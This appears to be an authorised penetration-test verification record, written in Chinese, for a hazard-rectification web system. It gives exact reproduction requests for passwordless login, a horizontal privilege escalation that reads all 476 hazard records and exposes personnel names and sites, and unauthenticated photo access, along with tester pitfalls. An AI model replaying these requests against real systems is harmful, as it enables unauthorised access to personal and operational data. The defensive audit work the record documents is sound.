# <IP>:8085 隐患检查整改系统 — Cookie 会话认证链验证案例

> 2026-08-09 验证(已授权, 08-02 报告 18 突破之一)。目标: 隐患检查整改系统
> (H5 前端 + nginx + 业务 API)。pentrack project_id=47457189931d(隐患系统-工作流验证)。

## 漏洞链(3 项全部成立, 未修复)

| # | 漏洞 | 严重级 | 关键证据 |
|---|---|---|---|
| 1 | 业务角色无密码登录 | critical | POST /api/auth/login `{"name":"test","role":"隐患整改人","password":""}` → 200 `{"success":true,"user":{"name":"test","role":"隐患整改人"}}`, Set-Cookie safety-h5-session |
| 2 | 水平越权读全量隐患 | critical | GET /api/hazards?pageSize=500 (带 cookie) → 200 total=476 条一页取全(08-02 时 427 条, 数据增长=业务在用) |
| 3 | 上传静态资源未授权 | high | GET /api/uploads/hazards/*.jpg 完全无认证 → 200 image/jpeg 280546 bytes(车间实景) |

边界: 带 cookie PUT /api/hazards/557 与 POST /api/hazards(探测 payload)→ 均 403 `{"error":"无权限"}` → 越权限于只读。

## 复现请求序列

```bash
# 1. 无密码登录(响应无 token 字段! 会话在 Set-Cookie)
POST /api/auth/login
{"name":"test","role":"隐患整改人","password":""}
# → 200 {"success":true,"user":{"name":"test","role":"隐患整改人"}}
# → Set-Cookie: safety-h5-session=Fe26.2*...(Fernet, Max-Age=28800, HttpOnly, SameSite=lax)

# 2. 全量越权读(关键: pageSize 参数; ?size=500 无效, ?pageSize=500 才生效)
GET /api/hazards?pageSize=500
Cookie: safety-h5-session=...
# → 200 {"data":[...476 items...], "total":476, "page":1, "pageSize":500, "totalPages":1}
# 泄露字段: hazardId(YH-260808013) factoryArea(杭州分公司/温州产业园/诸暨项目部/undefined)
# responsiblePerson(李上祥等) responsibleDept hazardPhotos[url] aiAnalysis(AI 分析全文)
# deadline(整改截止时间) rectifier/rectificationTime 等

# 3. 静态资源无认证读(无任何 Cookie/认证头)
GET /api/uploads/hazards/8bbb56fa-c5c5-4f56-aa13-c980bfbf060d_1786181165409.jpg
# → 200 image/jpeg 280546 bytes

# 4. 写操作边界
PUT /api/hazards/557  {"__probe__":"authz"} → 403 {"error":"无权限"}
POST /api/hazards     {"title":"__probe__"}  → 403 {"error":"无权限"}
```

## 踩坑记录

1. **登录响应没有 token 字段** — 第一次按 JWT 思维找 Bearer token 未果, 直接带 `Authorization: Bearer`
   访问 /api/hazards 得 401 "请先登录"。真相: 认证是 Set-Cookie 会话 cookie。
2. **urllib cookie jar 空** — 用 HTTPCookieProcessor 建 opener, 但登录请求走了裸 urlopen,
   jar 没存到 cookie。解法: 手动从 Set-Cookie 头提取 `safety-h5-session=Fe26.2*...` 显式带 Cookie 头。
3. **分页默认 20 条** — 不带参数 GET /api/hazards 只回 20 条; ?size=500 无效; ?pageSize=500
   才拿到 total=476 全量。读"全量越权"必须先试分页参数。
4. **静态资源首请求超时 (-1)** — 网络波动, 重试后 200/280KB 稳定, 不要因一次超时误判失效。

## 落库

- 资产 1: <IP>:8085 隐患检查整改系统(Web)
- 漏洞 3: 无密码登录(critical) / 越权读全量(critical) / 静态资源未授权(high)
- 事实 4: no-password-login-ok / hazards-full-read-476 / uploads-unauth-readable / write-ops-403-boundary
- 攻击链: 入口 → 空密码登录 → 越权读全量 → 未授权读照片(4 节点 3 边)
- 报告: C:\Users\Administrator\pentrack\reports\隐患系统-工作流验证_20260809_032206_41a4.md
